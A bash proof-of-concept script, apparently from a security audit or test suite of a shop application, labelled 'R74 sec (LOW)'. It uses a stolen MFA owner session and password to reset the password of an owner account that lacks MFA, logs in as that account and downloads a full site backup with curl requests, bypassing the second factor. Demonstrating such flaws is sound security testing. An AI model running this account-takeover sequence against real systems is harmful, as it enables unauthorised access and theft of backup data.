#!/bin/bash
# R74 sec (LOW, needs a password-only owner made with cli/admin-user.php --no-mfa): a stolen MFA owner session + its
# password (no TOTP) sets that owner's password in Admin -> Admin users (actor's password only, no code), signs in as it
# and downloads a full backup with no second factor.
. "$(dirname "$0")/lib.sh"
J=$W/out/stolen2.jar; E=$W/out/nomfa.jar
# victim's session; uses the CURRENT secret (the rotate script may have replaced it)
SEC=$W/out/attacker.totp; [ -s $SEC ] || SEC=$W/out/r74owner.totp
login $J r74owner R74-owner-password "$(php $W/scripts/totp.php $W/shop $SEC)"
ID=$(php -r '$d=new PDO("sqlite:'$W'/tmp/barebones-e2e-a/db/shop.sqlite"); echo $d->query("select id from admin_accounts where username=\"ops-nomfa\"")->fetchColumn();')
T=$(csrf $J admin_users); curl -s -b $J -c $J -o /dev/null -w "set ops-nomfa password %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode "account_id=$ID" --data-urlencode password=Attacker-chosen-pw-1 --data-urlencode current_password=R74-owner-password "$B?p=admin_users&action=password"
flash $J admin_users
login $E ops-nomfa Attacker-chosen-pw-1
P1=$(rows $E | grep -v -i 'before\|restore' | head -1 | cut -d'|' -f1); echo "backup: $P1"
T=$(csrf $E); curl -s -b $E -c $E -o $W/out/stolen2.tar -w "download as ops-nomfa, no code: %{http_code} %{content_type} %{size_download} bytes\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$P1" --data-urlencode current_password=Attacker-chosen-pw-1 "$B?p=backups&action=download"
